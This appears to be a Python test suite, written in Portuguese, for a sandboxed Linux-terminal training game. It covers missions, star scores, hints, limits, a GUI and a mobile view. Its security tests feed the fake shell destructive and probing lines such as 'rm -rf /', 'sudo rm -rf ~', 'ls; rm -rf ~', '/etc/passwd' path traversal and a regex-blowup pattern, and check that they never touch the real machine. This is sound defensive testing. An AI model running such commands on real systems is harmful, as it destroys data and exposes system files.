        self.assertEqual(s.dica(), (1, tl.missao("copiar").dicas[0]))
        self.assertEqual(s.estrelas(), 2)
        self.assertEqual(s.dica()[0], 2)
        self.assertEqual(s.estrelas(), 2)
        self.assertEqual(s.dica(), (3, tl.missao("copiar").dicas[2]))
        self.assertEqual(s.estrelas(), 1)
        self.assertEqual(s.dica(), (3, tl.missao("copiar").dicas[2]))  # Depois da terceira, repete a última
        self.assertEqual(s.dicas, 3)
        t = sessao("copiar")
        t.solucao()
        self.assertEqual(t.estrelas(), 1)

    def test_recomecar_zera_o_sistema_mas_nao_as_dicas_nem_a_solucao(self):
        s = sessao("copiar")
        s.dica()
        s.solucao()
        rodar(s, "cd logs", "rm -rf *", "echo oi > x")
        historico = list(s.historico)
        s.recomecar()
        self.assertEqual((s.cwd, s.terminal, s.dicas, s.viu_solucao, s.historico), (CASA, [], 1, True, historico))
        self.assertEqual(retrato(s), retrato(sessao()))
        self.assertEqual(s.estrelas(), 1)
        self.assertFalse(s.resolvida)

    def test_texto_de_estrelas(self):
        self.assertEqual([tl.texto_de_estrelas(n) for n in range(4)], ["☆☆☆", "★☆☆", "★★☆", "★★★"])


class TestProgresso(unittest.TestCase):
    def setUp(self):
        self.ambiente = AmbienteDeTeste()
        self.addCleanup(self.ambiente.encerrar)

    def test_comeca_vazio(self):
        self.assertEqual((tl.resolvidas(), tl.total_de_estrelas()), (0, 0))
        self.assertTrue(all(tl.estrelas_de(m.id) == 0 for m in tl.MISSOES))

    def test_a_primeira_vez_que_passa_grava_e_so_conta_uma_vez(self):
        s = resolver("onde_estou", "pwd")
        self.assertIsNone(cand_db.meta_obter("terminal_linux:onde_estou"))  # Conferir não grava: só verificar
        self.assertEqual(s.verificar(), 3)
        self.assertTrue(s.resolvida)
        self.assertEqual(cand_db.meta_obter("terminal_linux:onde_estou"), "3")
        self.assertIsNone(s.verificar())
        self.assertEqual((tl.resolvidas(), tl.total_de_estrelas(), tl.estrelas_de("onde_estou")), (1, 3, 3))

    def test_errada_nao_grava(self):
        s = resolver("onde_estou", "ls")
        self.assertIsNone(s.verificar())
        self.assertIsNone(cand_db.meta_obter("terminal_linux:onde_estou"))
        self.assertFalse(s.resolvida)

    def test_dicas_e_solucao_baixam_as_estrelas(self):
        s = sessao("listar")
        s.dica()
        s.executar("ls -l")
        self.assertEqual(s.verificar(), 2)
        s = sessao("entrar_pasta")
        s.solucao()
        s.executar("cd logs")
        self.assertEqual(s.verificar(), 1)
        self.assertEqual((tl.estrelas_de("listar"), tl.estrelas_de("entrar_pasta"), tl.total_de_estrelas()), (2, 1, 3))

    def test_so_a_melhor_nota_fica(self):
        tl.registrar("copiar", 1)
        tl.registrar("copiar", 3)
        tl.registrar("copiar", 2)
        self.assertEqual(tl.estrelas_de("copiar"), 3)
        s = sessao("copiar")
        s.solucao()
        s.executar("cp documentos/notas.txt backup")
        self.assertEqual(s.verificar(), 1)  # Passou de novo, com ajuda: a nota de antes não cai
        self.assertEqual(tl.estrelas_de("copiar"), 3)

    def test_registrar_so_aceita_de_1_a_3_e_missao_que_existe(self):
        for ruim in (0, 4, -1, "3", 2.5, None, True, [2]):
            with self.assertRaises(ValueError, msg=repr(ruim)):
                tl.registrar("copiar", ruim)
        for missao_ruim in ("nada", None, 3):
            with self.assertRaises(ValueError):
                tl.registrar(missao_ruim, 2)
            with self.assertRaises(ValueError):
                tl.estrelas_de(missao_ruim)
        self.assertEqual(tl.estrelas_de("copiar"), 0)

    def test_valor_estranho_no_banco_vale_zero(self):
        for valor in ("9", "abc", "", "0", "-1", "2.5", " 3"):
            cand_db.meta_salvar("terminal_linux:copiar", valor)
            self.assertEqual(tl.estrelas_de("copiar"), 0, valor)

    def test_cada_missao_tem_a_sua_chave_no_banco_do_app_e_mais_nada(self):
        for m in tl.MISSOES:
            tl.registrar(m.id, 2)
        with cand_db._conexao() as con:
            chaves = {l["chave"] for l in con.execute("SELECT chave FROM meta") if l["chave"].startswith("terminal_linux")}
        self.assertEqual(chaves, {"terminal_linux:" + m.id for m in tl.MISSOES})
        self.assertEqual((tl.resolvidas(), tl.total_de_estrelas()), (20, 40))


class TestSeguranca(SemBanco):
    def todas_as_linhas(self):
        linhas = [l for m in tl.MISSOES for sol in m.solucoes for l in sol] + list(HOSTIS)
        return linhas + [l for tentativas in (ERRADAS, CERTAS) for lista in tentativas.values() for seq in lista for l in seq]

    @contextlib.contextmanager
    def computador_de_verdade_proibido(self):
        """Tudo que abre arquivo, roda programa ou abre conexão passa a levantar AcessoProibido (que o terminal não consegue engolir)."""
        alvos = [(builtins, "open"), (io, "open"), (subprocess, "Popen"), (subprocess, "run"), (subprocess, "call"), (subprocess, "check_output"),
                 (shutil, "rmtree"), (shutil, "copy"), (shutil, "copyfile"), (shutil, "move"), (socket, "socket"), (tempfile, "mkdtemp"), (tempfile, "mkstemp"),
                 (glob, "glob")]
        alvos += [(os, n) for n in ("open", "remove", "unlink", "rename", "replace", "rmdir", "mkdir", "makedirs", "listdir", "scandir", "system", "popen", "startfile",
                                    "execv", "spawnv", "chmod", "walk", "kill")]
        with contextlib.ExitStack() as pilha:
            for modulo, nome in alvos:
                if hasattr(modulo, nome):
                    pilha.enter_context(mock.patch.object(modulo, nome, side_effect=proibido))
            yield

    def test_o_alarme_funciona(self):
        with self.computador_de_verdade_proibido():
            for acao in (lambda: open("x"), lambda: os.listdir("."), lambda: subprocess.run(["x"]), lambda: shutil.rmtree("x"), lambda: os.remove("x")):
                with self.assertRaises(AcessoProibido):
                    acao()

    def test_todas_as_missoes_e_linhas_hostis_rodam_sem_tocar_no_computador(self):
        with self.computador_de_verdade_proibido():
            for linha in self.todas_as_linhas():
                s = sessao("ips_diferentes")
                s.executar(linha)
                self.assertEqual(problemas(s), [], linha)
            for m in tl.MISSOES:
                for solucao in m.solucoes:
                    self.assertTrue(resolver(m.id, *solucao).conferir()[0], m.id)
            for missao_id, tentativas in list(ERRADAS.items()) + list(CERTAS.items()):
                for linhas in tentativas:
                    resolver(missao_id, *linhas).conferir()
            s = sessao()
            s.dica()
            s.solucao()
            s.recomecar()
            self.assertEqual(s.ultimas_linhas(), [])

    def test_o_fuzz_tambem_nao_toca_no_computador(self):
        r = random.Random(5070)
        with self.computador_de_verdade_proibido():
            s = sessao()
            for k in range(300):
                s.executar(self.linha_aleatoria(r))
                if k % 60 == 59:
                    s.recomecar()
            self.assertEqual(problemas(s), [])

    def test_linhas_hostis_nao_mudam_o_sistema_de_mentira_nem_mostram_nada_de_verdade(self):
        for linha in HOSTIS:
            with self.subTest(linha=linha):
                s = sessao()
                antes = retrato(s)
                resposta = "\n".join(saida(s, linha))
                self.assertNotIn("erro interno", resposta)
                self.assertNotRegex(resposta, r"root:x:|/bin/bash|/usr/bin|\[system\]")
                self.assertEqual(retrato(s), antes)
                self.assertEqual(s.cwd in (CASA, "/", "/home"), True)

    def test_a_raiz_do_treino_so_tem_a_casa_do_aluno(self):
        s = sessao()
        self.assertEqual(rodar(s, "cd /", "ls -a"), [".", "..", "home"])
        self.assertEqual(rodar(s, "ls /home"), ["aluno"])
        self.assertEqual(rodar(s, "find / -maxdepth 1"), ["find: opção '-maxdepth' não suportada neste treino (só -name e -type). Digite ajuda"])
        tudo = rodar(s, "find /")
        self.assertTrue(all(l == "/" or l.startswith("/home") for l in tudo))
        self.assertEqual(len(tudo), len(s.fs))
        self.assertEqual(rodar(s, "cat /etc/passwd"), ["cat: /etc/passwd: No such file or directory"])
        self.assertEqual(rodar(s, "cat ../../../../etc/passwd"), ["cat: ../../../../etc/passwd: No such file or directory"])
        self.assertEqual(rodar(s, "cat C:\\Windows\\win.ini"), ["cat: C:Windowswin.ini: No such file or directory"])  # Sem aspas, a barra invertida some, como no bash

    def test_nada_do_disco_de_verdade_aparece_na_tela(self):
        reais = set(os.listdir(os.getcwd())) | set(os.listdir(RAIZ)) | set(os.listdir(PASTA_DOS_MODULOS))
        reais -= {tl._nome(p) for p in tl._BASE if p != "/"}  # Nomes que existem nos dois lugares (scripts, por exemplo) não provam nada
        self.assertTrue(len(reais) > 20)
        s = sessao()
        vistos = []
        for linha in ("ls", "ls -la", "ls /", "ls ..", "ls ../..", "ls ~", "ls .", "find /", "find ~", "find .", "ls *", "cat *", "echo *", "grep -r a /", "grep -r a ~",
                      "ls -l /home", "cd ..", "ls", "cd /", "ls", "find . -name '*.py'", "find / -name '*.py'", "ls /*", "echo /*", "echo ../*"):
            vistos += saida(s, linha)
        palavras = {w for l in vistos for w in re.split(r"[\s:/]+", l)}
        self.assertEqual(palavras & reais, set())

    @staticmethod
    def linha_aleatoria(r):
        nomes = ["logs", "documentos", "projeto", "scripts", "backup", "leiame.txt", ".perfil", "logs/app.log", "logs/acesso.log", "documentos/lista.txt", "projeto/src",
                 "projeto/temp/*.tmp", "..", ".", "~", "/", "/home", "a", "b", "x y", "novo", "*", "*.txt", "d/e/f", "-", "--", ""]
        opcoes = ["-l", "-a", "-la", "-r", "-R", "-rf", "-f", "-n", "3", "-3", "-c", "-i", "-v", "-d,", "-d", ",", "-f1", "-f", "1", "-name", "-type", "f", "d", "'*.txt'",
                  "755", "644", "u+x", "g-w", "a=r", "999", "+x", "--help", "-p", "-x"]
        lixo = ["'", '"', "\\", "|", ">", ">>", "<", ";", "&", "&&", "||", "$HOME", "$(", "`", "(", ")", "{", "}", "#", "\t", "é", "日本", "😀", "\x00", "\x1b", "\n", "*",
                "?", "[", "]", "~", "!", "%", "="]
        comandos = list(tl.COMANDOS) + ["sudo", "foo", "./scripts/backup.sh", "/bin/ls", "../x", "echo", "echo", "cd", "cd", "ls", "ls", "cat", "grep", "rm", "mv", "cp",
                                         "mkdir", "touch", "chmod", "find"]
        if r.random() < 0.05:
            return "".join(r.choice(string.printable + "éç日") for _ in range(r.randint(1, 80)))
        partes = [r.choice(comandos)]
        for _ in range(r.randint(0, 5)):
            sorte = r.random()
            partes.append(r.choice(nomes if sorte < 0.45 else opcoes if sorte < 0.9 else lixo))
        linha = " ".join(partes)
        if r.random() < 0.25:
            linha += " | " + r.choice(comandos) + " " + r.choice(opcoes)
        if r.random() < 0.15:
            linha += " > " + r.choice(["novo", "logs/app.log", "x/y", "/", "~", "documentos", ""])
        return linha

    def test_fuzz_nunca_derruba_e_o_sistema_de_arquivos_continua_coerente(self):
        for semente in (1, 2, 3):
            r = random.Random(semente)
            s = sessao()
            for k in range(1500):
                linha = self.linha_aleatoria(r)
                resposta = s.executar(linha)
                self.assertNotIn("erro interno", resposta, repr(linha))
                ruins = problemas(s)
                self.assertEqual(ruins, [], repr(linha))
                if k % 100 == 99:
                    s.recomecar()

    def test_um_defeito_dentro_de_um_comando_vira_mensagem_e_o_treino_continua(self):
        def explode(s, args, entrada):
            raise RuntimeError("defeito de mentira")
        s = sessao()
        with mock.patch.dict(tl.COMANDOS, {"pwd": explode}):
            resposta = saida(s, "pwd")
            self.assertEqual(len(resposta), 1)
            self.assertIn("erro interno", resposta[0])
            self.assertNotIn("defeito de mentira", resposta[0])
        self.assertEqual(saida(s, "pwd"), [CASA])


class TestLimites(SemBanco):
    def test_linha_de_ate_300_letras_roda_e_a_de_301_e_recusada(self):
        s = sessao()
        ok = "echo " + "a" * 295
        self.assertEqual((len(ok), saida(s, ok)), (300, ["a" * 295]))
        longa = "echo " + "a" * 296
        resposta = saida(s, longa)
        self.assertEqual(resposta, ["bash: linha longa demais para este treino (máximo 300 letras)"])
        eco = s.terminal[-2]
        self.assertTrue(eco.endswith("…") and len(eco) <= len(s.prompt()) + 301)  # O eco da linha enorme também é cortado
        self.assertEqual(len(s.historico[-1]), 300)

    def test_saida_longa_e_cortada_em_200_linhas_com_aviso(self):
        s = sessao()
        rodar(s, "echo x > a", "cat a a a a a a a a a a > b", "cat b b b b b b b b b b > c")
        self.assertEqual(len(tl._linhas(texto(s, "c"))), 100)
        resposta = saida(s, "cat c c c")
        self.assertEqual(len(resposta), 201)
        self.assertEqual(resposta[:200], ["x"] * 200)
        self.assertIn("saída cortada", resposta[200])
        self.assertEqual(saida(s, "cat c c"), ["x"] * 200)  # 200 linhas certinhas não recebem aviso
        self.assertEqual(saida(s, "cat c c c | wc -l"), ["300"])  # O corte é só do que aparece na tela: o pipe leva tudo

    def test_linha_de_saida_enorme_tambem_e_cortada(self):
        s = sessao()
        rodar(s, "touch " + " ".join(f"arquivo_com_nome_longo_{k}" for k in range(8)))
        comando = "echo " + " ".join(["*"] * 120)
        self.assertLessEqual(len(comando), tl.LIMITE_LINHA)
        resposta = saida(s, comando)
        self.assertEqual(len(resposta), 1)
        self.assertEqual(len(resposta[0]), tl.LIMITE_LARGURA + 1)
        self.assertTrue(resposta[0].endswith("…"))
        self.assertEqual(problemas(s), [])

    def test_terminal_e_historico_tem_tamanho_maximo(self):
        s = sessao()
        for k in range(500):
            s.executar(f"echo {k}")
        self.assertEqual((len(s.terminal), len(s.historico)), (tl.LIMITE_TERMINAL, tl.LIMITE_HISTORICO))
        self.assertEqual(s.historico[-1], "echo 499")
        self.assertTrue(s.terminal[-1] == "499")
        self.assertEqual(len(s.ultimas_linhas()), 25)
        s.executar("echo " + "x" * 290)
        s.executar("echo " + "y" * 290)
        self.assertLessEqual(sum(len(l) + 1 for l in s.ultimas_linhas(25, 600)), 600)
        self.assertEqual(s.ultimas_linhas(25, 600)[-1], "y" * 290)

    def test_no_maximo_500_arquivos_e_pastas(self):
        s = sessao()
        k = 0
        while len(s.fs) < tl.LIMITE_NOS:
            rodar(s, "touch " + " ".join(f"f{k + j}" for j in range(40)))
            k += 40
        self.assertEqual(len(s.fs), tl.LIMITE_NOS)
        for linha in ("touch novo", "mkdir pasta", "mkdir -p x/y/z", "echo oi > outro", "cp leiame.txt copia", "cp -r documentos dc", "mkdir -p a/b"):
            resposta = saida(s, linha)
            self.assertTrue(any("No space left on device" in l for l in resposta), (linha, resposta))
        self.assertEqual(len(s.fs), tl.LIMITE_NOS)
        self.assertEqual(problemas(s), [])
        rodar(s, "rm f0 f1 f2")
        self.assertEqual(saida(s, "touch novo"), [])  # Apagou: tem lugar de novo

    def test_arquivo_de_no_maximo_8000_letras(self):
        s = sessao()
        linha = "echo " + "a" * 280 + " >> grande"
        respostas = [saida(s, linha) for _ in range(30)]
        self.assertEqual(len(texto(s, "grande")), tl.LIMITE_TEXTO)
        self.assertTrue(any(r == ["bash: grande: File too large"] for r in respostas))
        self.assertEqual(respostas[0], [])
        self.assertEqual(problemas(s), [])

    def test_padroes_do_grep_que_travariam_um_regex_comum_respondem_na_hora(self):
        s = sessao()
        rodar(s, "echo " + "a" * 280 + " > longa")
        padrao = "a*" * 120 + "b"
        inicio = time.monotonic()
        self.assertEqual(saida(s, f"grep '{padrao}' longa"), [])
        self.assertEqual(saida(s, f"grep -c '{padrao}' longa longa longa"), ["longa:0", "longa:0", "longa:0"])
        self.assertEqual(saida(s, "grep -c '" + "a*" * 140 + "' longa"), ["1"])
        self.assertLess(time.monotonic() - inicio, 3)

    def test_muitos_curingas_e_nomes_nao_travam(self):
        s = sessao()
        rodar(s, "touch " + " ".join(f"n{k}" for k in range(60)))
        inicio = time.monotonic()
        saida(s, "echo " + " ".join(["n*"] * 90))
        saida(s, "find /")
        saida(s, "ls -la")
        saida(s, "cp -r documentos x1")
        saida(s, "find / -name '*a*a*a*a*a*a*a*a*b'")
        self.assertLess(time.monotonic() - inicio, 3)


class TestSessao(SemBanco):
    def test_o_eco_mostra_o_prompt_e_a_linha_e_o_terminal_guarda_tudo(self):
        s = sessao()
        self.assertEqual(s.executar("pwd"), "aluno@treino:~$ pwd\n/home/aluno")
        rodar(s, "cd logs")
        self.assertEqual(s.executar("pwd"), "aluno@treino:~/logs$ pwd\n/home/aluno/logs")
        self.assertEqual(s.terminal, ["aluno@treino:~$ pwd", "/home/aluno", "aluno@treino:~$ cd logs", "aluno@treino:~/logs$ pwd", "/home/aluno/logs"])
        self.assertEqual(s.historico, ["pwd", "cd logs", "pwd"])
        self.assertEqual(s.linhas_da_saida(), ["/home/aluno/logs"])

    def test_duas_sessoes_nao_dividem_nada(self):
        a, b = sessao(), sessao("copiar")
        rodar(a, "touch so_da_a", "cd logs", "rm -rf ../documentos")
        self.assertIsNone(no(b, "so_da_a"))
        self.assertEqual((b.cwd, len(b.fs)), (CASA, len(sessao().fs)))
        self.assertEqual(b.terminal, [])

    def test_linhas_da_saida_tira_o_espaco_do_fim_e_as_vazias_finais(self):
        s = sessao()
        rodar(s, "echo 'a  ' > x", "echo >> x", "echo >> x", "cat x")
        self.assertEqual(s.linhas_da_saida(), ["a"])

    def test_ultimas_linhas_pega_so_o_fim_e_cabe_na_tela_do_celular(self):
        s = sessao()
        for k in range(40):
            s.executar(f"echo {k}")
        ultimas = s.ultimas_linhas()
        self.assertEqual((len(ultimas), ultimas[-1]), (25, "39"))
        self.assertEqual(s.ultimas_linhas(3), s.terminal[-3:])
        self.assertLessEqual(sum(len(l) + 1 for l in s.ultimas_linhas()), 5500)

    def test_ver_a_solucao_devolve_copias(self):
        s = sessao("mover")
        linhas = s.solucao()
        linhas.append("rm -rf ~")
        self.assertEqual(s.solucao(), list(tl.missao("mover").solucoes[0]))


class TestJanela(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.root = tkinter.Tk()
        cls.root.withdraw()

    @classmethod
    def tearDownClass(cls):
        cls.root.destroy()

    def setUp(self):
        self.ambiente = AmbienteDeTeste()
        self.addCleanup(self.ambiente.encerrar)

        class Escondida(ctk.CTkToplevel):  # Esconde a janela no instante em que ela nasce, antes de qualquer pintura
            def __init__(self, *args, **kwargs):
                super().__init__(*args, **kwargs)
                self.withdraw()
        patch = mock.patch.object(ctk, "CTkToplevel", Escondida)
        self.addCleanup(patch.stop)
        patch.start()

    def abrir(self):
        refs = tl_gui.abrir(self.root)
        self.addCleanup(lambda: refs["dialogo"].winfo_exists() and refs["dialogo"].destroy())
        self.assertEqual(refs["dialogo"].state(), "withdrawn")
        return refs

    def digitar(self, refs, linha):
        refs["linha"].delete(0, "end")
        refs["linha"].insert(0, linha)
        return refs["executar"]()

    def tela(self, refs):
        return refs["terminal"].get("1.0", "end")

    def textos(self, widget):
        achados = []
        for filho in widget.winfo_children():
            try:
                valor = filho.cget("text")
            except Exception:
                valor = None
            if isinstance(valor, str) and valor:
                achados.append(valor)
            achados += self.textos(filho)
        return achados

    def test_abre_com_a_lista_o_aviso_o_contador_e_a_primeira_missao(self):
        refs = self.abrir()
        primeira = tl.MISSOES[0]
        self.assertEqual(len(refs["botoes"]), 20)
        self.assertEqual(refs["contador"].cget("text"), "0 de 20 missões · 0 de 60 ★")
        self.assertEqual(refs["botoes"]["onde_estou"].cget("text"), "☆☆☆ 1. Onde estou?")
        self.assertEqual(refs["titulo"].cget("text"), primeira.titulo)
        self.assertEqual(refs["nivel"].cget("text").strip(), "Nível 1 · Navegar")
        self.assertEqual(refs["historia"].cget("text"), primeira.historia)
        self.assertEqual(refs["objetivo"].cget("text"), "🎯 Objetivo: " + primeira.objetivo)
        self.assertEqual(refs["rotulo_prompt"].cget("text"), "aluno@treino:~$ ")
        self.assertEqual(refs["terminal"].cget("state"), "disabled")  # O terminal é só para ler: se digita na linha de baixo
        self.assertEqual(self.tela(refs).strip(), "")
        self.assertIn(tl.AVISO, self.textos(refs["dialogo"]))  # O aviso fica na tela o tempo todo
        self.assertTrue(refs["dialogo"].bind("<Escape>"))
        self.assertTrue(all(refs["linha"]._entry.bind(tecla) for tecla in ("<Return>", "<Up>", "<Down>")))  # Enter executa e as setas repetem comandos

    def test_executar_mostra_o_comando_e_a_resposta_e_limpa_a_linha(self):
        refs = self.abrir()
        novas = self.digitar(refs, "ls logs")
        self.assertEqual(novas, "aluno@treino:~$ ls logs\nacesso.log\napp.log\nsistema.log")
        self.assertEqual(self.tela(refs).strip(), novas)
        self.assertEqual(refs["linha"].get(), "")
        self.digitar(refs, "cd logs")
        self.assertEqual(refs["rotulo_prompt"].cget("text"), "aluno@treino:~/logs$ ")
        self.assertTrue(self.tela(refs).rstrip().endswith("aluno@treino:~$ cd logs"))
        self.assertEqual(self.digitar(refs, "   "), "")  # Linha vazia não faz nada
        self.assertEqual(self.digitar(refs, "pwd"), "aluno@treino:~/logs$ pwd\n/home/aluno/logs")

    def test_o_terminal_nao_deixa_digitar_nele(self):
        refs = self.abrir()
        refs["terminal"].insert("end", "intruso")  # Um teclado de verdade cai no CTkTextbox desligado e nada entra
        self.assertNotIn("intruso", self.tela(refs))

    def test_acertar_mostra_a_faixa_com_estrelas_e_marca_a_lista(self):
        refs = self.abrir()
        self.digitar(refs, "pwd")
        self.assertEqual(refs["banner"].winfo_manager(), "pack")
        self.assertEqual(refs["texto_banner"].cget("text"), "🎉 Missão cumprida! ★★★")
        self.assertEqual(refs["botao_proxima"].cget("text"), "Próxima: O que tem aqui? ▶")
        self.assertEqual(refs["contador"].cget("text"), "1 de 20 missões · 3 de 60 ★")
        self.assertEqual(refs["botoes"]["onde_estou"].cget("text"), "★★★ 1. Onde estou?")
        self.assertEqual(cand_db.meta_obter("terminal_linux:onde_estou"), "3")
        refs["botao_proxima"].invoke()
        self.assertEqual(refs["titulo"].cget("text"), "O que tem aqui?")
        self.assertEqual(refs["banner"].winfo_manager(), "")  # A faixa é só da missão resolvida
        refs["escolher"]("onde_estou")
        self.assertEqual(refs["banner"].winfo_manager(), "pack")  # Voltou nela: a sessão lembra que já deu certo

    def test_errar_nao_mostra_faixa_nem_grava(self):
        refs = self.abrir()
        self.digitar(refs, "ls")
        self.assertEqual(refs["banner"].winfo_manager(), "")
        self.assertIsNone(cand_db.meta_obter("terminal_linux:onde_estou"))
        self.assertEqual(refs["contador"].cget("text"), "0 de 20 missões · 0 de 60 ★")

    def test_a_ultima_missao_nao_tem_botao_de_proxima(self):
        refs = self.abrir()
        ultima = tl.MISSOES[-1]
        refs["escolher"](ultima.id)
        for linha in ultima.solucoes[0]:
            self.digitar(refs, linha)
        self.assertIn("Foi a última missão!", refs["texto_banner"].cget("text"))
        self.assertEqual(refs["botao_proxima"].winfo_manager(), "")

    def test_historico_com_as_setas(self):
        refs = self.abrir()
        for linha in ("pwd", "ls -x", "ls -l"):
            self.digitar(refs, linha)
        self.assertEqual(refs["historico"](1), "break")
        self.assertEqual(refs["linha"].get(), "")  # Para baixo sem ter subido não faz nada
        pegos = []
        for _ in range(4):
            self.assertEqual(refs["historico"](-1), "break")
            pegos.append(refs["linha"].get())
        self.assertEqual(pegos, ["ls -l", "ls -x", "pwd", "pwd"])  # Parou no mais antigo
        refs["historico"](1)
        self.assertEqual(refs["linha"].get(), "ls -x")
        refs["historico"](1)
        refs["historico"](1)
        self.assertEqual(refs["linha"].get(), "")  # Passou do mais novo: volta à linha vazia
        self.digitar(refs, "pwd")
        refs["historico"](-1)
        self.assertEqual(refs["linha"].get(), "pwd")  # Depois de um comando novo, a seta recomeça do último

    def test_historico_vazio_nao_quebra(self):
        refs = self.abrir()
        self.assertEqual(refs["historico"](-1), "break")
        self.assertEqual(refs["linha"].get(), "")

    def test_dica_vem_uma_por_clique_ate_tres(self):
        refs = self.abrir()
        m = tl.MISSOES[0]
        for n in (1, 2, 3, 3):
            self.assertEqual(refs["dica"](), n)
            texto = refs["mensagem"].cget("text")
            self.assertIn(f"Dica {n} de 3: {m.dicas[n - 1]}", texto)
        self.assertIn("última dica", refs["mensagem"].cget("text"))
        self.digitar(refs, "pwd")
        self.assertEqual(refs["texto_banner"].cget("text"), "🎉 Missão cumprida! ★☆☆")  # Viu as três dicas: uma estrela

    def test_ver_solucao_pede_um_segundo_clique(self):
        refs = self.abrir()
        refs["escolher"]("copia_de_seguranca")
        self.assertIsNone(refs["ver_solucao"]())
        self.assertEqual(refs["botao_solucao"].cget("text"), tl_gui.SOLUCAO_CONFIRMAR)
        self.assertNotIn("cp -r documentos backup", refs["mensagem"].cget("text"))
        self.assertEqual(refs["ver_solucao"](), ["cp -r documentos backup"])
        self.assertIn("   cp -r documentos backup", refs["mensagem"].cget("text"))
        self.assertEqual(refs["botao_solucao"].cget("text"), tl_gui.SOLUCAO)
        self.digitar(refs, "cp -r documentos backup")
        self.assertEqual(refs["texto_banner"].cget("text"), "🎉 Missão cumprida! ★☆☆")  # Ver a solução vale uma estrela

    def test_qualquer_outra_acao_desfaz_o_pedido_de_confirmacao(self):
        refs = self.abrir()
        refs["ver_solucao"]()
        refs["dica"]()
        self.assertEqual(refs["botao_solucao"].cget("text"), tl_gui.SOLUCAO)
        refs["ver_solucao"]()
        self.digitar(refs, "pwd")
        self.assertEqual(refs["botao_solucao"].cget("text"), tl_gui.SOLUCAO)
        self.assertIsNone(refs["ver_solucao"]())  # Voltou a pedir o primeiro clique
        refs["escolher"]("listar")
        self.assertEqual(refs["botao_solucao"].cget("text"), tl_gui.SOLUCAO)

    def test_recomecar_limpa_o_terminal_e_o_sistema_mas_guarda_as_dicas(self):
        refs = self.abrir()
        self.digitar(refs, "rm -rf *")
        self.digitar(refs, "ls")
        self.assertTrue(self.tela(refs).rstrip().endswith("aluno@treino:~$ ls"))  # O ls não achou nada para mostrar
        refs["dica"]()
        refs["recomecar"]()
        self.assertEqual(self.tela(refs).strip(), "")
        self.assertEqual(refs["rotulo_prompt"].cget("text"), "aluno@treino:~$ ")
        self.assertIn("Recomeçou", refs["mensagem"].cget("text"))
        self.assertIn("aluno@treino:~$ ls\nbackup\ndocumentos", self.digitar(refs, "ls"))
        self.assertEqual(refs["dica"](), 2)  # A dica de antes continua contando

    def test_trocar_de_missao_guarda_o_que_foi_feito_em_cada_uma(self):
        refs = self.abrir()
        self.digitar(refs, "cd logs")
        refs["escolher"]("ler_arquivo")
        self.assertEqual(self.tela(refs).strip(), "")
        self.assertEqual(refs["rotulo_prompt"].cget("text"), "aluno@treino:~$ ")
        self.assertEqual(refs["titulo"].cget("text"), "Ler o bilhete")
        self.digitar(refs, "cat leiame.txt")
        refs["escolher"]("onde_estou")
        self.assertEqual(refs["rotulo_prompt"].cget("text"), "aluno@treino:~/logs$ ")
        self.assertIn("aluno@treino:~$ cd logs", self.tela(refs))
        self.assertEqual(refs["banner"].winfo_manager(), "")

    def test_clicar_na_lista_troca_de_missao(self):
        refs = self.abrir()
        refs["botoes"]["ips_diferentes"].invoke()
        self.assertEqual((refs["titulo"].cget("text"), refs["nivel"].cget("text").strip()), ("Quantos IPs diferentes?", "Nível 4 · Administração"))

    def test_ao_reabrir_continua_da_primeira_nao_resolvida(self):
        tl.registrar("onde_estou", 3)
        tl.registrar("listar", 2)
        refs = self.abrir()
        self.assertEqual(refs["titulo"].cget("text"), "Entrar na pasta de logs")
        self.assertEqual(refs["contador"].cget("text"), "2 de 20 missões · 5 de 60 ★")
        self.assertEqual(refs["botoes"]["listar"].cget("text"), "★★☆ 2. O que tem aqui?")
        self.assertEqual(refs["banner"].winfo_manager(), "")  # O sistema de arquivos começa limpo, então a faixa só vem depois de acertar na janela

    def test_ao_resolver_tudo_o_contador_fecha_em_60(self):
        refs = self.abrir()
        for m in tl.MISSOES:
            refs["escolher"](m.id)
            for linha in m.solucoes[0]:
                self.digitar(refs, linha)
        self.assertEqual(refs["contador"].cget("text"), "20 de 20 missões · 60 de 60 ★")

    def test_comandos_aceitos_abre_uma_janela_so_e_traz_para_a_frente(self):
        refs = self.abrir()
        janela = refs["ver_comandos"]()
        self.assertEqual(janela.state(), "withdrawn")
        caixa = [w for w in janela.winfo_children() if isinstance(w, ctk.CTkTextbox)][0]
        self.assertEqual(caixa.get("1.0", "end").strip(), tl.texto_de_ajuda().strip())
        self.assertIs(refs["ver_comandos"](), janela)
        janela.destroy()
        novo = refs["ver_comandos"]()
        self.assertIsNot(novo, janela)
        novo.destroy()

    def test_comando_perigoso_na_janela_so_mexe_no_sistema_de_mentira(self):
        refs = self.abrir()
        with mock.patch.object(subprocess, "Popen", side_effect=proibido), mock.patch.object(os, "system", side_effect=proibido), \
                mock.patch.object(builtins, "open", side_effect=proibido):
            self.assertIn("operação recusada neste treino", self.digitar(refs, "rm -rf /"))
            self.assertIn("não usa sudo", self.digitar(refs, "sudo rm -rf ~"))
            self.assertIn("não suportado", self.digitar(refs, "ls; rm -rf ~"))
            self.assertIn("No such file or directory", self.digitar(refs, "cat /etc/passwd"))
            self.digitar(refs, "rm -rf *")
            self.assertEqual(refs["terminal"].cget("state"), "disabled")

    def test_cada_missao_so_ganha_sessao_quando_e_aberta(self):
        refs = self.abrir()
        self.assertEqual(set(refs["sessoes"]), {"onde_estou"})  # A sessão de uma missão só nasce quando ela é aberta
        refs["escolher"]("listar")
        self.assertEqual(set(refs["sessoes"]), {"onde_estou", "listar"})


class TestCelular(unittest.TestCase):
    def setUp(self):
        self.ambiente = AmbienteDeTeste()
        self.addCleanup(self.ambiente.encerrar)
        patch = mock.patch.object(celular_tl, "_sessoes", OrderedDict())
        self.addCleanup(patch.stop)
        patch.start()

    def tela(self, acao="abrir", dados=None, campos=None):
        """A tela como a página do celular a receberia: depois da conferência do motor (limite de blocos, ações e nomes de campo)."""
        if acao == "abrir":
            return celular.validar(celular_tl.abrir())
        return celular.validar(celular_tl.agir(acao, dados or {}, campos or {}))

    def itens(self, tela):
        return [i for b in tela["blocos"] if b["t"] == "opcoes" for i in b["itens"]]

    def textos(self, tela):
        return "\n".join(b["texto"] for b in tela["blocos"] if b["t"] in ("texto", "secao", "aviso"))

    def avisos(self, tela):
        return [(b["texto"], b["ok"]) for b in tela["blocos"] if b["t"] == "aviso"]

    def copias(self, tela):
        return [b["texto"] for b in tela["blocos"] if b["t"] == "copiar"]

    def chave(self, tela):
        achadas = {i["dados"]["s"] for i in self.itens(tela) if "s" in i["dados"]}
        self.assertEqual(len(achadas), 1)
        return achadas.pop()

    def abrir_missao(self, missao_id):
